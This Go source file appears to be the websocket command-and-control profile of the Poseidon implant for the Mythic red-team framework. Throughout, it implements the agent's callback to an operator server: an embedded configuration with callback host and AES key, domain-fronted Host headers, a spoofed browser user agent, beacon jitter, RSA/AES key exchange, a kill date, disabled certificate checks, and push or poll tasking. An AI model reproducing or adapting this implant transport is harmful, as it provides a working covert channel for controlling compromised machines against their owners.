//go:build (linux || darwin) && websocket

package profiles

import (
	"context"
	"crypto/rsa"
	"crypto/tls"
	"encoding/base64"
	"encoding/json"
	"fmt"
	"math/rand"
	"net"
	"net/http"
	"os"
	"strconv"
	"strings"
	"sync"
	"time"

	"github.com/MythicAgents/poseidon/Payload_Type/poseidon/agent_code/pkg/responses"
	"github.com/MythicAgents/poseidon/Payload_Type/poseidon/agent_code/pkg/utils"

	// 3rd Party

	"github.com/gorilla/websocket"

	// Poseidon
	"github.com/MythicAgents/poseidon/Payload_Type/poseidon/agent_code/pkg/utils/crypto"
	"github.com/MythicAgents/poseidon/Payload_Type/poseidon/agent_code/pkg/utils/structs"
)

// Websocket C2 profile variables from https://github.com/MythicC2Profiles/websocket/blob/master/C2_Profiles/websocket/mythic/c2_functions/websocket.py
// base64 encoded version of the JSON initial configuration of Websocket
var websocket_initial_config string

type WebsocketInitialConfig struct {
	CallbackHost           string
	CallbackPort           uint
	Killdate               string
	Interval               uint
	Jitter                 uint
	EncryptedExchangeCheck bool
	AESPSK                 string
	Endpoint               string
	DomainFront            string
	TaskingType            string
	UserAgent              string
}

func (e *WebsocketInitialConfig) UnmarshalJSON(data []byte) error {
	alias := map[string]interface{}{}
	err := json.Unmarshal(data, &alias)
	if err != nil {
		return err
	}
	if v, ok := alias["callback_host"]; ok {
		e.CallbackHost = v.(string)
	}
	if v, ok := alias["callback_port"]; ok {
		e.CallbackPort = uint(v.(float64))
	}
	if v, ok := alias["killdate"]; ok {
		e.Killdate = v.(string)
	}
	if v, ok := alias["callback_interval"]; ok {
		e.Interval = uint(v.(float64))
	}
	if v, ok := alias["callback_jitter"]; ok {
		e.Jitter = uint(v.(float64))
	}
	if v, ok := alias["encrypted_exchange_check"]; ok {
		e.EncryptedExchangeCheck = v.(bool)
	}
	if v, ok := alias["AESPSK"]; ok {
		e.AESPSK = v.(string)
	}
	if v, ok := alias["ENDPOINT_REPLACE"]; ok {
		e.Endpoint = v.(string)
	}
	if v, ok := alias["domain_front"]; ok {
		e.DomainFront = v.(string)
	}
	if v, ok := alias["tasking_type"]; ok {
		e.TaskingType = v.(string)
	}
	if v, ok := alias["USER_AGENT"]; ok {
		e.UserAgent = v.(string)
	}
	return nil
}

const TaskingTypePush = "Push"
const TaskingTypePoll = "Poll"

type C2Websockets struct {
	HostHeader            string
	BaseURL               string
	Interval              int
	Jitter                int
	ExchangingKeys        bool
	UserAgent             string
	Key                   string
	RsaPrivateKey         *rsa.PrivateKey
	Endpoint              string
	TaskingType           string
	Killdate              time.Time
	FinishedStaging       bool
	PushChannel           chan structs.MythicMessage
	interruptSleepChannel chan bool

	writeLock sync.Mutex
	dialLock  sync.Mutex
	staging   sync.WaitGroup

	// stateLock protects the active connection and the start/stop state.
	stateLock sync.Mutex
	conn      *websocket.Conn
	ctx       context.Context
	cancel    context.CancelFunc
	stopped   chan struct{}
}

func (e *C2Websockets) MarshalJSON() ([]byte, error) {
	e.stateLock.Lock()
	defer e.stateLock.Unlock()
	alias := map[string]interface{}{
		"HostHeader":             e.HostHeader,
		"BaseURL":                e.BaseURL,
		"Interval":               e.Interval,
		"Jitter":                 e.Jitter,
		"UserAgent":              e.UserAgent,
		"EncryptionKey":          e.Key,
		"Websocket URL Endpoint": e.Endpoint,
		"TaskingType":            e.TaskingType,
		"KillDate":               e.Killdate,
	}
	return json.Marshal(alias)
}

var websocketDialer = websocket.Dialer{
	HandshakeTimeout: websocket.DefaultDialer.HandshakeTimeout,
	TLSClientConfig: &tls.Config{
		InsecureSkipVerify: true,
	},
}

// New creates a new HTTP C2 profile from the package's global variables and returns it
func init() {
	initialConfigBytes, err := base64.StdEncoding.DecodeString(websocket_initial_config)
	if err != nil {
		utils.PrintDebug(fmt.Sprintf("error trying to decode initial websocket config, exiting: %v\n", err))
		os.Exit(1)
	}
	initialConfig := WebsocketInitialConfig{}
	err = json.Unmarshal(initialConfigBytes, &initialConfig)
	if err != nil {
		utils.PrintDebug(fmt.Sprintf("error trying to unmarshal initial websocket config, exiting: %v\n", err))
		os.Exit(1)
	}
	var finalUrl string
	var lastSlash int
	if initialConfig.CallbackPort == 443 && strings.Contains(initialConfig.CallbackHost, "wss://") {
		finalUrl = initialConfig.CallbackHost
	} else if initialConfig.CallbackPort == 80 && strings.Contains(initialConfig.CallbackHost, "ws://") {
		finalUrl = initialConfig.CallbackHost
	} else {
		lastSlash = strings.Index(initialConfig.CallbackHost[8:], "/")
		if lastSlash == -1 {
			//there is no 3rd slash
			finalUrl = fmt.Sprintf("%s:%d", initialConfig.CallbackHost, initialConfig.CallbackPort)
		} else {
			//there is a 3rd slash, so we need to splice in the port
			lastSlash += 8 // adjust this back to include our offset initially
			//fmt.Printf("index of last slash: %d\n", last_slash)
			//fmt.Printf("splitting into %s and %s\n", string(callback_host[0:last_slash]), string(callback_host[last_slash:]))
			finalUrl = fmt.Sprintf("%s:%d%s", initialConfig.CallbackHost[0:lastSlash], initialConfig.CallbackPort, initialConfig.CallbackHost[lastSlash:])
		}
	}
	if finalUrl[len(finalUrl)-1:] != "/" {
		finalUrl = finalUrl + "/"
	}
	profile := C2Websockets{
		HostHeader:            initialConfig.DomainFront,
		BaseURL:               finalUrl,
		UserAgent:             initialConfig.UserAgent,
		Key:                   initialConfig.AESPSK,
		Endpoint:              initialConfig.Endpoint,
		PushChannel:           make(chan structs.MythicMessage, 100),
		interruptSleepChannel: make(chan bool, 1),
	}

	// Convert sleep from string to integer
	profile.Interval = int(initialConfig.Interval)
	if profile.Interval < 0 {
		profile.Interval = 0
	}

	// Convert jitter from string to integer
	profile.Jitter = int(initialConfig.Jitter)
	if profile.Jitter < 0 {
		profile.Jitter = 0
	}

	profile.ExchangingKeys = initialConfig.EncryptedExchangeCheck

	if len(profile.UserAgent) <= 0 {
		profile.UserAgent = "Mozilla/5.0 (Macintosh; U; Intel Mac OS X; en) AppleWebKit/419.3 (KHTML, like Gecko) Safari/419.3"
	}

	if initialConfig.TaskingType == "" || initialConfig.TaskingType == "Poll" {
		profile.TaskingType = "Poll"
	} else {
		profile.TaskingType = "Push"
	}
	killDateString := fmt.Sprintf("%sT00:00:00.000Z", initialConfig.Killdate)
	killDateTime, err := time.Parse("2006-01-02T15:04:05.000Z", killDateString)
	if err != nil {
		os.Exit(1)
	}
	profile.Killdate = killDateTime
	RegisterAvailableC2Profile(&profile)
	go profile.CreateMessagesForEgressConnections()
}
func (c *C2Websockets) Sleep() {
	if ctx := c.currentContext(); ctx != nil {
		c.sleep(ctx)
	}
}
func (c *C2Websockets) sleep(ctx context.Context) {
	select {
	case <-ctx.Done():
	case <-c.interruptSleepChannel:
	case <-time.After(time.Second * time.Duration(GetSleepTime())):
	}
}
func (c *C2Websockets) checkForKillDate(ctx context.Context) {
	ticker := time.NewTicker(time.Minute)
	defer ticker.Stop()
	for {
		select {
		case <-ctx.Done():
			return
		case <-ticker.C:
			if time.Now().After(c.GetKillDate()) {
				os.Exit(1)
			}
		}
	}
}
func (c *C2Websockets) IsP2P() bool {
	return false
}
func (c *C2Websockets) currentContext() context.Context {
	c.stateLock.Lock()
	defer c.stateLock.Unlock()
	return c.ctx
}
func (c *C2Websockets) isPush() bool {
	c.stateLock.Lock()
	defer c.stateLock.Unlock()
	return c.TaskingType == TaskingTypePush
}
func (c *C2Websockets) IsRunning() bool {
	ctx := c.currentContext()
	return ctx != nil && ctx.Err() == nil
}
func (c *C2Websockets) Start() {
	c.stateLock.Lock()
	if c.ctx != nil {
		// The previous reader and check-ins may still be shutting down.
		c.stateLock.Unlock()
		return
	}
	ctx, cancel := context.WithCancel(context.Background())
	c.ctx, c.cancel = ctx, cancel
	c.stopped = make(chan struct{})
	taskingType := c.TaskingType
	c.stateLock.Unlock()

	defer func() {
		c.stateLock.Lock()
		c.stopLocked()
		c.stateLock.Unlock()

		c.staging.Wait()
		c.stateLock.Lock()
		close(c.stopped)
		c.ctx, c.cancel, c.stopped = nil, nil, nil
		c.stateLock.Unlock()
	}()

	if taskingType == TaskingTypePoll {
		for ctx.Err() == nil {
			checkIn := c.checkIn(ctx)
			// If we successfully checkin, get our new ID and start looping
			if strings.Contains(checkIn.Status, "success") {
				SetMythicID(checkIn.ID)
				SetAllEncryptionKeys(c.Key)
				break
			}
			c.sleep(ctx)
		}
		for ctx.Err() == nil {
			// loop through all task responses
			message := responses.CreateMythicPollMessage()
			encResponse, _ := json.Marshal(message)
			//fmt.Printf("Sending to Mythic: %v\n", string(encResponse))
			// send a message out to Mythic
			resp := c.sendMessage(ctx, encResponse)
			if len(resp) > 0 {
				//fmt.Printf("Raw resp: \n %s\n", string(resp))
				taskResp := structs.MythicMessageResponse{}
				err := json.Unmarshal(resp, &taskResp)
				if err != nil {
					utils.PrintDebug(fmt.Sprintf("Error unmarshal response to task response: %s", err.Error()))
					c.sleep(ctx)
					continue
				}
				// async handle the response back
				select {
				case responses.HandleInboundMythicMessageFromEgressChannel <- taskResp:
				case <-ctx.Done():
					return
				}
			}
			c.sleep(ctx)
		}
	} else {
		go c.checkForKillDate(ctx)
		c.getData(ctx)
	}
}
func (c *C2Websockets) Stop() {
	c.stateLock.Lock()
	stopped := c.stopLocked()
	c.stateLock.Unlock()

	if stopped != nil {
		<-stopped
	}
}

// stopLocked cancels the active context and unblocks any socket I/O.
func (c *C2Websockets) stopLocked() <-chan struct{} {
	if c.cancel != nil {
		c.cancel()
	}
	if c.conn != nil {
		c.conn.Close()
		c.conn = nil
	}
	return c.stopped
}
func (c *C2Websockets) UpdateConfig(parameter string, value string) {
	c.stateLock.Lock()
	changingConnectionParameter := false
	changingConnectionType := parameter == "TaskingType" && c.TaskingType != value
	switch parameter {
	case "HostHeader":
		c.HostHeader = value
		changingConnectionParameter = true
	case "BaseURL":
		c.BaseURL = value
		changingConnectionParameter = true
	case "Interval":
		newInt, err := strconv.Atoi(value)
		if err == nil {
			c.Interval = newInt
		}
		go func() {
			c.interruptSleepChannel <- true
		}()
	case "Jitter":
		newInt, err := strconv.Atoi(value)
		if err == nil {
			c.Jitter = newInt
		}
		go func() {
			c.interruptSleepChannel <- true
		}()
	case "UserAgent":
		c.UserAgent = value
		changingConnectionParameter = true
	case "EncryptionKey":
		c.Key = value
	case "Endpoint":
		c.Endpoint = value
	case "Killdate":
		killDateString := fmt.Sprintf("%sT00:00:00.000Z", value)
		killDateTime, err := time.Parse("2006-01-02T15:04:05.000Z", killDateString)
		if err == nil {
			c.Killdate = killDateTime
		}
	case "TaskingType":
		changingConnectionParameter = true
		if value == TaskingTypePush {
			c.TaskingType = TaskingTypePush
		} else if value == TaskingTypePoll {
			c.TaskingType = TaskingTypePoll
		}
	}
	var stopped <-chan struct{}
	if changingConnectionParameter {
		stopped = c.stopLocked()
	}
	c.stateLock.Unlock()
	if parameter == "EncryptionKey" {
		SetAllEncryptionKeys(value)
	}
	if changingConnectionParameter {
		// disconnect and reconnect for the new connection parameter values
		if stopped != nil {
			<-stopped
		}
		go c.Start()
		if changingConnectionType {
			// if we're changing between push/poll let mythic know to refresh
			responses.P2PConnectionMessageChannel <- structs.P2PConnectionMessage{
				Source:        GetMythicID(),
				Destination:   GetMythicID(),
				Action:        "remove",
				C2ProfileName: "websocket",
			}
		}
	}
}
func (c *C2Websockets) GetPushChannel() chan structs.MythicMessage {
	c.stateLock.Lock()
	defer c.stateLock.Unlock()
	if c.ctx != nil && c.ctx.Err() == nil && c.TaskingType == TaskingTypePush {
		return c.PushChannel
	}
	return nil
}

// CreateMessagesForEgressConnections is responsible for checking if we have messages to send
// and sends them out to Mythic
func (c *C2Websockets) CreateMessagesForEgressConnections() {
	// got a message that needs to go to one of the c.ExternalConnection
	for {
		msg := <-c.PushChannel
		raw, err := json.Marshal(msg)
		if err != nil {
			utils.PrintDebug(fmt.Sprintf("Failed to marshal message to Mythic: %v\n", err))
			continue
		}
		//fmt.Printf("Sending message outbound to websocket: %v\n", msg)
		if ctx := c.currentContext(); ctx != nil {
			c.sendMessage(ctx, raw)
		}
	}
}

func (c *C2Websockets) GetSleepTime() int {
	c.stateLock.Lock()
	defer c.stateLock.Unlock()
	if c.ctx == nil || c.ctx.Err() != nil {
		return -1
	}
	if c.TaskingType == TaskingTypePush {
		return 0
	}
	if c.Jitter > 0 {
		jit := float64(rand.Int()%c.Jitter) / float64(100)
		jitDiff := float64(c.Interval) * jit
		if int(jit*100)%2 == 0 {
			return c.Interval + int(jitDiff)
		} else {
			return c.Interval - int(jitDiff)
		}
	} else {
		return c.Interval
	}
}
func (c *C2Websockets) GetSleepInterval() int {
	c.stateLock.Lock()
	defer c.stateLock.Unlock()
	return c.Interval
}
func (c *C2Websockets) GetSleepJitter() int {
	c.stateLock.Lock()
	defer c.stateLock.Unlock()
	return c.Jitter
}
func (c *C2Websockets) GetKillDate() time.Time {
	c.stateLock.Lock()
	defer c.stateLock.Unlock()
	return c.Killdate
}
func (c *C2Websockets) SetSleepInterval(interval int) string {
	c.stateLock.Lock()
	defer c.stateLock.Unlock()
	if c.TaskingType == TaskingTypePush {
		return fmt.Sprintf("Sleep interval not used for Push style C2 Profile\n")
	}
	if interval >= 0 {
		c.Interval = interval
		go func() {
			c.interruptSleepChannel <- true
		}()
		return fmt.Sprintf("Sleep interval updated to %ds\n", interval)
	} else {
		return fmt.Sprintf("Sleep interval not updated, %d is not >= 0", interval)
	}

}
func (c *C2Websockets) SetSleepJitter(jitter int) string {
	c.stateLock.Lock()
	defer c.stateLock.Unlock()
	if c.TaskingType == TaskingTypePush {
		return fmt.Sprintf("Jitter interval not used for Push style C2 Profile\n")
	}
	if jitter >= 0 && jitter <= 100 {
		c.Jitter = jitter
		go func() {
			c.interruptSleepChannel <- true
		}()
		return fmt.Sprintf("Jitter updated to %d%% \n", jitter)
	} else {
		return fmt.Sprintf("Jitter not updated, %d is not between 0 and 100", jitter)
	}
}
func (c *C2Websockets) ProfileName() string {
	return "websocket"
}
func (c *C2Websockets) GetConfig() string {
	jsonString, err := json.MarshalIndent(c, "", "  ")
	if err != nil {
		return fmt.Sprintf("Failed to get config: %v\n", err)
	}
	return string(jsonString)
}
func (c *C2Websockets) checkIn(ctx context.Context) structs.CheckInMessageResponse {
	if ctx.Err() != nil {
		return structs.CheckInMessageResponse{}
	}
	checkin := CreateCheckinMessage()
	checkinMsg, err := json.Marshal(checkin)
	if err != nil {
		utils.PrintDebug(fmt.Sprintf("error trying to marshal checkin data\n"))
	}
	for ctx.Err() == nil {
		if c.ExchangingKeys {
			//fmt.Printf("exchanging keys is true in Checkin\n")
			for !c.negotiateKey(ctx) {
				utils.PrintDebug(fmt.Sprintf("failed to negotiate key, trying again\n"))
				if ctx.Err() != nil {
					return structs.CheckInMessageResponse{}
				}
			}
		}
		resp := c.sendMessage(ctx, checkinMsg)
		if ctx.Err() != nil || c.isPush() {
			return structs.CheckInMessageResponse{}
		}
		response := structs.CheckInMessageResponse{}
		err := json.Unmarshal(resp, &response)
		if err != nil {
			utils.PrintDebug(fmt.Sprintf("Error unmarshaling checkin response: %s", err.Error()))
			return structs.CheckInMessageResponse{Status: "failed"}
		}

		if len(response.ID) > 0 {
			// only continue on if we actually get an ID
			SetMythicID(response.ID)
			c.ExchangingKeys = false
			c.FinishedStaging = true
			SetAllEncryptionKeys(c.Key)
			return response
		}
	}
	return structs.CheckInMessageResponse{}
}

func (c *C2Websockets) negotiateKey(ctx context.Context) bool {
	if ctx.Err() != nil {
		return false
	}
	sessionID := utils.GenerateSessionID()
	pub, priv := crypto.GenerateRSAKeyPair()
	c.RsaPrivateKey = priv
	//initMessage := structs.EKEInit{}
	initMessage := structs.EkeKeyExchangeMessage{}
	initMessage.Action = "staging_rsa"
	initMessage.SessionID = sessionID
	initMessage.PubKey = base64.StdEncoding.EncodeToString(pub)

	// Encode and encrypt the json message
	raw, err := json.Marshal(initMessage)

	if err != nil {
		utils.PrintDebug(fmt.Sprintf("Error marshaling data: %s", err.Error()))
		return false
	}
	resp := c.sendMessage(ctx, raw)
	if ctx.Err() != nil {
		return false
	}
	if c.isPush() {
		return true
	}
	//decryptedResponse := crypto.RsaDecryptCipherBytes(resp, c.RsaPrivateKey)
	sessionKeyResp := structs.EkeKeyExchangeMessageResponse{}

	err = json.Unmarshal(resp, &sessionKeyResp)
	if err != nil {
		utils.PrintDebug(fmt.Sprintf("Error unmarshaling RsaResponse %s", err.Error()))
		return false
	}

	//log.Printf("Received EKE response: %+v\n", sessionKeyResp)
	// Save the new AES session key
	encryptedSesionKey, _ := base64.StdEncoding.DecodeString(sessionKeyResp.SessionKey)
	decryptedKey := crypto.RsaDecryptCipherBytes(encryptedSesionKey, c.RsaPrivateKey)
	c.Key = base64.StdEncoding.EncodeToString(decryptedKey) // Save the new AES session key
	c.ExchangingKeys = false
	c.FinishedStaging = true
	SetAllEncryptionKeys(c.Key)
	if len(sessionKeyResp.UUID) > 0 {
		SetMythicID(sessionKeyResp.UUID)
	} else {
		return false
	}
	return true
}
func (c *C2Websockets) SetEncryptionKey(newKey string) {
	c.Key = newKey
	c.ExchangingKeys = false
}
func (c *C2Websockets) FinishNegotiateKey(resp []byte) bool {
	sessionKeyResp := structs.EkeKeyExchangeMessageResponse{}

	err := json.Unmarshal(resp, &sessionKeyResp)
	if err != nil {
		utils.PrintDebug(fmt.Sprintf("Error unmarshaling eke response: %s\n", err.Error()))
		return false
	}
	if len(sessionKeyResp.UUID) > 0 {
		SetMythicID(sessionKeyResp.UUID) // Save the new, temporary UUID
	} else {
		return false
	}
	encryptedSessionKey, _ := base64.StdEncoding.DecodeString(sessionKeyResp.SessionKey)
	decryptedKey := crypto.RsaDecryptCipherBytes(encryptedSessionKey, c.RsaPrivateKey)
	c.Key = base64.StdEncoding.EncodeToString(decryptedKey) // Save the new AES session key
	c.ExchangingKeys = false
	SetAllEncryptionKeys(c.Key)
	return true
}

// discardConnection retires the socket that failed. A reader or writer can
// report an error after the other has already installed its replacement.
func (c *C2Websockets) discardConnection(conn *websocket.Conn) {
	c.stateLock.Lock()
	defer c.stateLock.Unlock()
	if c.conn != conn {
		return
	}
	conn.Close()
	c.conn = nil
	IncrementFailedConnection(c.ProfileName())
}

func (c *C2Websockets) connection(ctx context.Context) *websocket.Conn {
	c.dialLock.Lock()
	defer c.dialLock.Unlock()

	c.stateLock.Lock()
	if ctx.Err() != nil {
		c.stateLock.Unlock()
		return nil
	}
	if c.conn != nil {
		conn := c.conn
		c.stateLock.Unlock()
		return conn
	}
	header := make(http.Header)
	header.Set("User-Agent", c.UserAgent)
	if len(c.HostHeader) > 0 {
		header.Set("Host", c.HostHeader)
	}
	push := c.TaskingType == TaskingTypePush
	if push {
		header.Set("Accept-Type", "Push")
	}
	url := fmt.Sprintf("%s%s", c.BaseURL, c.Endpoint)
	c.stateLock.Unlock()

	for ctx.Err() == nil {
		conn, err := dialWebsocket(ctx, url, header)
		if err != nil {
			c.stateLock.Lock()
			if ctx.Err() != nil {
				c.stateLock.Unlock()
				return nil
			}
			IncrementFailedConnection(c.ProfileName())
			c.stateLock.Unlock()
			utils.PrintDebug(fmt.Sprintf("Error connecting to websocket server: %v", err))
			if push {
				waitWebsocketRetry(ctx)
			} else {
				c.sleep(ctx)
			}
			continue
		}
		c.stateLock.Lock()
		if ctx.Err() != nil {
			c.stateLock.Unlock()
			conn.Close()
			return nil
		}
		c.conn = conn
		if push {
			negotiate := !c.FinishedStaging && c.ExchangingKeys
			c.staging.Add(1)
			go func() {
				defer c.staging.Done()
				if negotiate {
					c.negotiateKey(ctx)
				} else {
					c.checkIn(ctx)
				}
			}()
		}
		c.stateLock.Unlock()
		utils.PrintDebug("Connected to websocket server")
		return conn
	}
	return nil
}

func dialWebsocket(ctx context.Context, url string, header http.Header) (*websocket.Conn, error) {
	dialer := websocketDialer
	var stopClosing func() bool
	dialer.NetDialContext = func(dialContext context.Context, network, addr string) (net.Conn, error) {
		conn, err := (&net.Dialer{}).DialContext(dialContext, network, addr)
		if err == nil {
			// Interrupt an upgrade stalled after the TCP dial completes.
			stopClosing = context.AfterFunc(ctx, func() { conn.Close() })
		}
		return conn, err
	}
	conn, _, err := dialer.DialContext(ctx, url, header)
	if stopClosing != nil {
		stopClosing()
	}
	return conn, err
}

func waitWebsocketRetry(ctx context.Context) {
	select {
	case <-ctx.Done():
	case <-time.After(time.Second):
	}
}

// sendMessage serializes writes and keeps each poll paired with its response.
func (c *C2Websockets) sendMessage(ctx context.Context, payload []byte) []byte {
	c.writeLock.Lock()
	defer c.writeLock.Unlock()
	if ctx.Err() != nil {
		return nil
	}

	push := c.isPush()
	if len(c.Key) != 0 {
		payload = c.encryptMessage(payload)
	}
	id := GetMythicID()
	if id == "" {
		id = UUID
	}
	message := structs.Message{Data: base64.StdEncoding.EncodeToString(append([]byte(id), payload...))}
	for i := 0; i < 5; i++ {
		conn := c.connection(ctx)
		if conn == nil {
			return nil
		}
		if time.Now().After(c.GetKillDate()) {
			os.Exit(1)
		}
		if err := conn.WriteJSON(message); err != nil {
			utils.PrintDebug(fmt.Sprintf("Error writing to websocket: %v", err))
			c.discardConnection(conn)
			if push {
				waitWebsocketRetry(ctx)
			}
			continue
		}
		if push {
			return nil
		}

		resp := structs.Message{}
		err := conn.ReadJSON(&resp)
		if ctx.Err() != nil {
			return nil
		}
		if err != nil {
			utils.PrintDebug(fmt.Sprintf("Error reading from polling connection: %v", err))
			c.discardConnection(conn)
			continue
		}

		if payload := c.decodeMessage(resp); payload != nil {
			return payload
		}
		c.sleep(ctx)
	}
	return nil
}

func (c *C2Websockets) decodeMessage(message structs.Message) []byte {
	raw, err := base64.StdEncoding.DecodeString(message.Data)
	if err != nil {
		utils.PrintDebug(fmt.Sprintf("Error decoding base64 data: %v", err))
		return nil
	}
	if len(raw) < 36 {
		utils.PrintDebug("length of data < 36")
		return nil
	}

	payload := raw[36:] // Remove the payload UUID.
	if len(c.Key) != 0 {
		payload = c.decryptMessage(payload)
		if len(payload) == 0 {
			return nil
		}
	}
	return payload
}

// getData is responsible for checking for new messages from Mythic
// and sending them off to get processed internally
func (c *C2Websockets) getData(ctx context.Context) {
	for ctx.Err() == nil {
		conn := c.connection(ctx)
		if conn == nil {
			return
		}
		resp := structs.Message{}
		err := conn.ReadJSON(&resp)
		if ctx.Err() != nil {
			return
		}
		var payload []byte
		if err == nil {
			payload = c.decodeMessage(resp)
		} else {
			utils.PrintDebug(fmt.Sprintf("Error reading from push connection: %v", err))
		}
		if payload == nil {
			c.discardConnection(conn)
			waitWebsocketRetry(ctx)
			continue
		}
		if c.FinishedStaging {
			taskResp := structs.MythicMessageResponse{}
			err = json.Unmarshal(payload, &taskResp)
			if err != nil {
				utils.PrintDebug(fmt.Sprintf("Failed to unmarshal message into MythicResponse: %v\n", err))
			}
			//utils.PrintDebug(fmt.Sprintf("Raw message from mythic going to HandleInboundMythicMessageFromEgressChannel: %v\n", taskResp))
			select {
			case responses.HandleInboundMythicMessageFromEgressChannel <- taskResp:
			case <-ctx.Done():
				return
			}
		} else {
			if c.ExchangingKeys {
				//fmt.Printf("exchanging keys is true in getData\n")
				// this will be our response to the initial staging message
				if c.FinishNegotiateKey(payload) {
					//fmt.Printf("finished negotiating key, sending checkin\n")
					c.checkIn(ctx)
				} else {
					// we ran into some sort of issue during the staging process, so start it again
					//fmt.Printf("c.FinishNegotiateKey returned false, trying negotiate again\n")
					c.negotiateKey(ctx)
				}
			} else {
				// should be the result of c.Checkin()
				checkinResp := structs.CheckInMessageResponse{}
				err = json.Unmarshal(payload, &checkinResp)
				if checkinResp.Status == "success" {
					SetMythicID(checkinResp.ID)
					c.FinishedStaging = true
					c.ExchangingKeys = false
					// once we check in successfully with Push, attempt to get any missing Poll messages
				} else {
					utils.PrintDebug(fmt.Sprintf("Failed to checkin, got a weird message: %s\n", string(payload)))
				}
				utils.PrintDebug("adding missed poll messages to push messages")
				missedMessages := responses.CreateMythicPollMessage()
				select {
				case c.PushChannel <- *missedMessages:
				case <-ctx.Done():
					return
				}
				utils.PrintDebug("added missed poll messages")
			}
		}
	}
}
func (c *C2Websockets) encryptMessage(msg []byte) []byte {
	key, _ := base64.StdEncoding.DecodeString(c.Key)
	return crypto.AesEncrypt(key, msg)
}
func (c *C2Websockets) decryptMessage(msg []byte) []byte {
	key, _ := base64.StdEncoding.DecodeString(c.Key)
	return crypto.AesDecrypt(key, msg)
}
